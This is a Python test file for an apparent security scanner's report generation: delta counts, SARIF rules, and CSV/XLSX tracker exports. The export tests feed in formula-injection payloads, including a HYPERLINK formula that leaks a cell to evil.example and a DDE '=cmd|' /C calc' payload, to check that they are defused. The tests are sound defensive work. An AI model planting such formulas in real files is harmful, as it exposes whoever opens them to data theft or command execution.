"""Reports that say what happened: a delta whose groups add up to its net change,
SARIF rules that do not borrow another finding's severity, tracker exports that
open as text, and report generation that survives one odd finding."""

import csv
import io
import json
import uuid
from datetime import UTC, datetime

from docx import Document
from openpyxl import load_workbook

from app import signoff
from app.enums import Confidence, FindingStatus, ScanEngine, Severity
from app.models import Finding
from app.rbac import Role
from app.reporting import delta as delta_mod
from app.reporting import machine, tracker
from app.reporting.textsafe import clean, defuse_formula, scrub

# ── delta ────────────────────────────────────────────────────────────────────


def _row(fid: str, status: str) -> dict:
    return {"id": fid, "status": status, "severity": "high", "priority": "p2", "title": fid}


def _dataset(observed: dict[str, str], unobserved: dict[str, str] | None = None) -> dict:
    return {
        "findings": [_row(fid, st) for fid, st in observed.items()],
        "not_observed": [_row(fid, st) for fid, st in (unobserved or {}).items()],
    }


def _ids(delta: dict, group: str) -> list[str]:
    return sorted(f["id"] for f in delta[group])


def _adds_up(delta: dict) -> bool:
    c = delta["counts"]
    moved = (
        c["new"]
        + c["reopened"]
        - c["newly_resolved"]
        - c["newly_accepted"]
        - c["closed_other"]
        - c["no_longer_observed"]
        - c["removed"]
        - c["now_leads"]
    )
    return delta["net_change"] == moved == delta["open_now"] - delta["open_base"]


def test_delta_every_transition_lands_in_exactly_one_group() -> None:
    base = delta_mod.build_snapshot(
        _dataset(
            {
                "stays-open": "open",
                "moves-on": "confirmed",
                "fixed": "retest",
                "fixed-legacy": "in_progress",
                "accepted": "confirmed",
                "false-positive": "open",
                "vanished": "assigned",
                "deleted": "open",
                "was-closed": "closed",
                "was-accepted": "risk_accepted",
                "was-fp": "false_positive",
                "closed-stays-closed": "closed",
                "accepted-then-fixed": "risk_accepted",
                "closed-then-unseen": "closed",
            }
        )
    )
    now = _dataset(
        {
            "stays-open": "open",
            "moves-on": "in_progress",  # still open, further along
            "fixed": "closed",
            "fixed-legacy": "remediated",
            "accepted": "risk_accepted",
            "false-positive": "false_positive",
            "was-closed": "reopened",  # a regression
            "was-accepted": "open",  # acceptance revoked
            "was-fp": "open",
            "closed-stays-closed": "closed",
            "accepted-then-fixed": "closed",
            "brand-new": "open",
            "new-in-triage": "confirmed",
            "new-already-fixed": "closed",
            "new-already-accepted": "risk_accepted",
            "new-false-positive": "false_positive",
        },
        unobserved={
            "vanished": "assigned",  # open, but the latest scan no longer reports it
            "closed-then-unseen": "reopened",
            "never-in-a-report": "open",
        },
    )
    d = delta_mod.compute_delta(now, base)

    assert _ids(d, "new") == ["brand-new", "new-in-triage"]
    assert _ids(d, "reopened") == ["was-accepted", "was-closed", "was-fp"]
    assert _ids(d, "newly_resolved") == ["fixed", "fixed-legacy"]
    assert _ids(d, "newly_accepted") == ["accepted"]
    assert _ids(d, "closed_other") == ["false-positive"]
    assert _ids(d, "no_longer_observed") == ["vanished"]
    assert _ids(d, "still_open") == ["moves-on", "stays-open"]
    assert _ids(d, "other_changes") == [
        "accepted-then-fixed",
        "closed-then-unseen",
        "new-already-accepted",
        "new-already-fixed",
        "new-false-positive",
    ]
    assert [r["id"] for r in d["removed"]] == ["deleted"]

    # Nothing is listed twice, and the only findings in no group are the two
    # that did not change at all as far as either report is concerned.
    listed = [f["id"] for g in delta_mod.GROUPS for f in d[g]] + [r["id"] for r in d["removed"]]
    assert len(listed) == len(set(listed))
    # (The snapshot's one key that is no finding's, the gate record, aside.)
    everything = (set(base) - {delta_mod.GATE}) | {
        f["id"] for f in now["findings"] + now["not_observed"]
    }
    assert everything - set(listed) == {"closed-stays-closed", "never-in-a-report"}

    # Open then: 8 (the first eight rows). Open now: the 2 that stayed, 2 new, 3 reopened.
    assert (d["open_base"], d["open_now"], d["net_change"]) == (8, 7, -1)
    assert _adds_up(d)


def test_delta_net_change_cases_the_old_arithmetic_got_wrong() -> None:
    base = delta_mod.build_snapshot(_dataset({"a": "open", "b": "open", "c": "open"}))

    # Became false positive / stopped being observed: both leave the open count.
    d = delta_mod.compute_delta(
        _dataset({"a": "false_positive", "c": "open"}, unobserved={"b": "open"}), base
    )
    assert d["net_change"] == -2 and _adds_up(d)

    # New but already closed: never open, so it adds nothing — and is not "new".
    d = delta_mod.compute_delta(
        _dataset({"a": "open", "b": "open", "c": "open", "n1": "closed", "n2": "risk_accepted"}),
        base,
    )
    assert d["net_change"] == 0 and d["new"] == [] and d["counts"]["other_changes"] == 2

    # No base at all (the first delta): everything open is new.
    d = delta_mod.compute_delta(_dataset({"a": "open", "b": "closed"}), {})
    assert (d["open_base"], d["open_now"], d["net_change"]) == (0, 1, 1)
    assert _ids(d, "new") == ["a"] and _adds_up(d)

    # A snapshot with entries this version cannot read is not a crash.
    odd = {"a": {"status": "open"}, "x": {"status": "no-such-status"}, "y": "garbage", "z": {}}
    d = delta_mod.compute_delta(_dataset({"a": "open"}), odd)
    assert d["net_change"] == 0 and _ids(d, "still_open") == ["a"]


# ── SARIF ────────────────────────────────────────────────────────────────────


def _sarif_finding(**over) -> dict:
    base = {
        "title": "Finding",
        "description": "",
        "severity": "low",
        "cwe": "CWE-1021",
        "cve": "",
        "owasp_category": "A05:2021",
        "cvss4_score": 2.0,
        "cvss4_vector": "",
        "priority": "p4",
        "status": "open",
        "confidence": "high",
        "severity_confirmed": False,
        "endpoint": "/",
        "target_hostname": "api.example.test",
        "resolution": None,
    }
    return {**base, **over}


def _sarif(findings: list[dict]) -> dict:
    data = {"findings": findings, "meta": {"version": "0.1"}, "project": {"name": "P"}}
    return json.loads(machine.sarif_bytes(data))["runs"][0]


def test_sarif_findings_sharing_a_cwe_keep_their_own_rule_and_severity() -> None:
    csp = _sarif_finding(
        title="Missing security header: content-security-policy",
        severity="low",
        cvss4_score=2.3,
        resolution={"short_term": "Send a CSP.", "permanent_fix": "Tighten it."},
    )
    clickjack = _sarif_finding(
        title="Page can be framed by any origin (clickjacking)",
        severity="high",
        cvss4_score=7.1,
        resolution={"short_term": "Send frame-ancestors.", "permanent_fix": "Deny framing."},
    )
    run = _sarif([csp, clickjack])
    rules = {r["id"]: r for r in run["tool"]["driver"]["rules"]}
    assert len(rules) == 2 and all(rid.startswith("CWE-1021/") for rid in rules)
    by_title = {r["shortDescription"]["text"]: r for r in rules.values()}
    low, high = by_title[csp["title"]], by_title[clickjack["title"]]
    assert low["properties"]["security-severity"] == "2.3"
    assert high["properties"]["security-severity"] == "7.1"
    assert "frame-ancestors" in high["help"]["text"] and "CSP" in low["help"]["text"]
    assert "external/cwe/cwe-1021" in high["properties"]["tags"]
    # Every result points at its own rule and states its own severity.
    for result, f in zip(run["results"], [csp, clickjack], strict=True):
        assert rules[result["ruleId"]]["shortDescription"]["text"] == f["title"]
        assert result["properties"]["severity"] == f["severity"]
        assert result["properties"]["security-severity"] == f"{f['cvss4_score']:.1f}"
    assert [r["level"] for r in run["results"]] == ["note", "error"]


def test_sarif_same_issue_on_two_targets_shares_a_rule_showing_the_worst_score() -> None:
    a = _sarif_finding(title="Verbose error page", cwe="CWE-209", cvss4_score=3.1)
    b = _sarif_finding(
        title="Verbose error page",
        cwe="CWE-209",
        cvss4_score=6.9,
        severity="medium",
        target_hostname="b.example.test",
        cve="CVE-2024-0001",
    )
    run = _sarif([a, b])
    (rule,) = run["tool"]["driver"]["rules"]
    assert rule["id"] == "CWE-209/verbose-error-page"
    assert rule["properties"]["security-severity"] == "6.9"
    assert "CVE-2024-0001" in rule["properties"]["tags"]
    assert [r["properties"]["security-severity"] for r in run["results"]] == ["3.1", "6.9"]


def test_sarif_rule_ids_for_long_and_cweless_titles() -> None:
    stem = "A very long finding title that goes on and on " * 4
    run = _sarif(
        [
            _sarif_finding(title=stem + "ending one", cwe=""),
            _sarif_finding(title=stem + "ending two", cwe=""),
            _sarif_finding(title="!!!", cwe=""),
        ]
    )
    ids = [r["id"] for r in run["tool"]["driver"]["rules"]]
    assert len(set(ids)) == 3 and all(i.startswith("riftscope-") for i in ids)
    assert ids[2] == "riftscope-finding" and all(len(i) < 110 for i in ids)


# ── tracker exports ──────────────────────────────────────────────────────────

_FORMULAS = [
    '=HYPERLINK("http://evil.example/?"&A1,"click")',
    "+1+1",
    "-2+3",
    "@SUM(A1:A9)",
    "\tTabbed",
    "\r=1+1",
]


def _tracker_finding(**over) -> dict:
    base = {
        "id": str(uuid.uuid4()),
        "title": "Ordinary finding",
        "severity": "medium",
        "priority": "p3",
        "status": "open",
        "cvss4_score": 5.5,
        "cwe": "CWE-79",
        "cve": "",
        "owasp_category": "A03:2021",
        "target_hostname": "api.example.test",
        "endpoint": "/search",
        "assignee": "Tess Tester",
        "confidence": "high",
    }
    return {**base, **over}


def test_csv_export_defuses_formulas() -> None:
    findings = [_tracker_finding(title=f, endpoint=f, assignee=f) for f in _FORMULAS]
    findings.append(_tracker_finding(title="Plain = sign in the middle", endpoint="/a-b"))
    text = tracker.csv_bytes({"findings": findings}, "en").decode("utf-8-sig")
    rows = list(csv.reader(io.StringIO(text)))
    header, body = rows[0], rows[1:]
    cols = {name: header.index(name) for name in ("Title", "Endpoint", "Assignee")}
    for row, formula in zip(body, _FORMULAS, strict=False):
        for col in cols.values():
            assert row[col] == "'" + formula  # opens as text, content intact
    assert body[-1][cols["Title"]] == "Plain = sign in the middle"
    assert body[-1][cols["Endpoint"]] == "/a-b"
    # No cell anywhere in the sheet starts with a formula trigger.
    assert not [c for row in body for c in row if c[:1] in ("=", "+", "-", "@", "\t", "\r")]


def test_xlsx_export_stores_strings_not_formulas() -> None:
    findings = [_tracker_finding(title=f, endpoint=f, assignee=f) for f in _FORMULAS]
    ws = load_workbook(io.BytesIO(tracker.xlsx_bytes({"findings": findings}, "en"))).active
    assert ws.max_row == len(_FORMULAS) + 1
    for row in ws.iter_rows(min_row=2):
        assert all(c.data_type == "s" for c in row if c.value is not None)
    assert [ws.cell(row=i, column=2).value for i in range(2, 5)] == _FORMULAS[:3]


def test_exports_drop_control_characters_instead_of_failing() -> None:
    nasty = "bell\x07 null\x00 vt\x0b esc\x1b[31m sep\x1f lone\ud800 end￾"
    f = _tracker_finding(title=nasty, endpoint=nasty, assignee=nasty)
    wb = load_workbook(io.BytesIO(tracker.xlsx_bytes({"findings": [f]}, "en")))
    assert wb.active.cell(row=2, column=2).value == "bell null vt esc[31m sep lone end"
    tracker.csv_bytes({"findings": [f]}, "en").decode("utf-8-sig")  # encodes cleanly

    assert clean("keeps\ttabs\nand newlines\r") == "keeps\ttabs\nand newlines\r"
    assert scrub({"k\x00": ["a\x01", ("b\x02", 3), {"n": None}]}) == {
        "k": ["a", ("b", 3), {"n": None}]
    }
    assert defuse_formula("safe") == "safe" and defuse_formula("") == ""


# ── end to end: one odd finding cannot fail a project's reports ──────────────


def _finding(db, target, title: str, status=FindingStatus.OPEN, **kw) -> Finding:
    """A finding a person wrote, with something behind it and signed off: a
    finding of a report's body (app/signoff.py). One called false is not
    signed; ``signed=False`` leaves any other unsigned."""
    signed = kw.get("signed", status != FindingStatus.FALSE_POSITIVE)
    f = Finding(
        project_id=target.project_id,
        target_id=target.id,
        fingerprint="fp-" + uuid.uuid4().hex[:12],
        title=title,
        description=kw.get("description", "Recorded by hand."),
        severity=kw.get("severity", Severity.MEDIUM),
        confidence=Confidence.MEDIUM,
        engine=ScanEngine.BASELINE,
        cwe=kw.get("cwe", "CWE-79"),
        owasp_category="A03:2021",
        endpoint=kw.get("endpoint", "/search"),
        param="q",
        evidence=kw.get("evidence", "Seen by hand on the page."),
        status=status,
        is_manual=True,
        signed_off_at=datetime.now(UTC) if signed else None,
        signed_off_origin=signoff.PERSON if signed else "",
    )
    db.add(f)
    db.commit()
    return f


def _gen(client, project_id, kind, fmt, lang="en", base=None):
    body = {"kind": kind, "format": fmt, "lang": lang}
    if base:
        body["base_report_id"] = base
    return client.post(f"/api/projects/{project_id}/reports", json=body)


def _download(client, report_id) -> bytes:
    return client.get(f"/api/reports/{report_id}/download").content


def test_odd_finding_does_not_break_any_report_format(client, make_user, login, make_target, db):
    login(make_user(Role.LEAD))
    target = make_target(ready=True)
    _finding(db, target, "Ordinary reflected XSS")
    odd = _finding(
        db,
        target,
        "=cmd|' /C calc'!A0 \x1b[31mred\x07\x0b",
        description="Body with \x01 control \x1f characters",
        endpoint="@SUM(1+1)\x08",
        evidence="\x02\x03 raw \x7f bytes",
    )
    pid = target.project_id
    for kind, fmt in (
        ("technical", "docx"),
        ("executive", "docx"),
        ("tracker", "xlsx"),
        ("tracker", "csv"),
        ("tracker", "jira"),
        ("technical", "sarif"),
        ("technical", "json"),
        ("delta", "docx"),
        ("technical", "pdf"),
    ):
        r = _gen(client, pid, kind, fmt)
        assert r.status_code == 201, (kind, fmt, r.text)

    reports = {
        (r["kind"], r["format"]): r["id"] for r in client.get(f"/api/projects/{pid}/reports").json()
    }
    rows = list(
        csv.reader(io.StringIO(_download(client, reports[("tracker", "csv")]).decode("utf-8-sig")))
    )
    by_id = {row[0]: row for row in rows[1:]}
    assert by_id[str(odd.id)][1] == "'=cmd|' /C calc'!A0 [31mred"
    assert by_id[str(odd.id)][10] == "'@SUM(1+1)"
    ws = load_workbook(io.BytesIO(_download(client, reports[("tracker", "xlsx")]))).active
    titles = {ws.cell(row=i, column=2).value for i in range(2, ws.max_row + 1)}
    assert "=cmd|' /C calc'!A0 [31mred" in titles  # text cell: not evaluated, not prefixed
    doc = Document(io.BytesIO(_download(client, reports[("technical", "docx")])))
    text = "\n".join(p.text for p in doc.paragraphs)
    assert "=cmd|' /C calc'!A0 [31mred" in text and "Ordinary reflected XSS" in text


def test_delta_report_end_to_end(client, make_user, login, make_target, db) -> None:
    """The stored findings move between two reports; the delta's JSON, DOCX and
    PDF all describe the same groups, in English and Bahasa Indonesia."""
    from app.models import Project, Report, User
    from app.reporting import docx_report
    from app.reporting import html as html_r
    from app.reporting.dataset import build_dataset

    login(make_user(Role.LEAD))
    target = make_target(ready=True)
    pid = target.project_id
    stays = _finding(db, target, "Stays open")
    fixed = _finding(db, target, "Gets fixed", FindingStatus.RETEST)
    fp = _finding(db, target, "Turns out to be a false positive")
    accepted = _finding(db, target, "Risk gets accepted", FindingStatus.CONFIRMED)
    regressed = _finding(db, target, "Comes back", FindingStatus.CLOSED)
    base = _gen(client, pid, "tracker", "json").json()

    fixed.status = FindingStatus.CLOSED
    fp.status = FindingStatus.FALSE_POSITIVE
    accepted.status = FindingStatus.RISK_ACCEPTED
    regressed.status = FindingStatus.REOPENED
    db.commit()
    fresh = _finding(db, target, "Found since")
    _finding(db, target, "Found and already fixed", FindingStatus.CLOSED)

    meta = _gen(client, pid, "delta", "json", base=base["id"])
    assert meta.status_code == 201, meta.text
    d = json.loads(_download(client, meta.json()["id"]))["delta"]
    assert d["counts"] == {
        "new": 1,
        "reopened": 1,
        "newly_resolved": 1,
        "newly_accepted": 1,
        "closed_other": 1,
        "no_longer_observed": 0,
        "other_changes": 1,
        "still_open": 1,
        "removed": 0,
        "now_leads": 0,
    }
    assert [f["id"] for f in d["new"]] == [str(fresh.id)]
    assert [f["id"] for f in d["closed_other"]] == [str(fp.id)]
    assert [f["id"] for f in d["still_open"]] == [str(stays.id)]
    # 4 open in the base (stays, fixed, fp, accepted); 3 now (stays, regressed, fresh).
    assert (d["open_base"], d["open_now"], d["net_change"]) == (4, 3, -1)
    assert _adds_up(d)

    # The renderers show every group, including the two this change added.
    db.expire_all()
    project = db.get(Project, pid)
    data = build_dataset(db, project, "en", db.query(User).first())
    base_snapshot = db.get(Report, uuid.UUID(base["id"])).snapshot
    delta = delta_mod.compute_delta(data, base_snapshot)
    # Exercise the two groups a hand-made project cannot reach without a scan.
    delta["no_longer_observed"] = delta["still_open"][:1]
    delta["removed"] = [{"id": "gone", "title": "Deleted finding", "severity": "low"}]
    for lang, closed_label, other_label, net in (
        ("en", "False positive or otherwise closed", "Other status changes", "-1 (4 then, 3 now)"),
        (
            "id",
            "Positif palsu atau ditutup dengan cara lain",
            "Perubahan status lainnya",
            "-1 (4 saat itu, 3 sekarang)",
        ),
    ):
        page = html_r.render_html(data, "delta", lang, delta, None)
        assert closed_label in page and other_label in page and net in page
        assert "Turns out to be a false positive" in page and "Deleted finding" in page
        assert page.count('<div class="card g ') == 8  # one tile per group
        doc = Document(io.BytesIO(docx_report.render_docx(data, "delta", lang, delta, None)))
        text = "\n".join(p.text for p in doc.paragraphs)
        assert f"{closed_label} (1)" in text and f"{other_label} (1)" in text and net in text
        assert "Deleted finding" in text
        tables = "\n".join(c.text for t in doc.tables for row in t.rows for c in row.cells)
        assert "Turns out to be a false positive" in tables and "Found and already fixed" in tables

    for fmt in ("docx", "pdf"):
        r = _gen(client, pid, "delta", fmt, "id", base=base["id"])
        assert r.status_code == 201, r.text
    assert _download(client, r.json()["id"]).startswith(b"%PDF-")
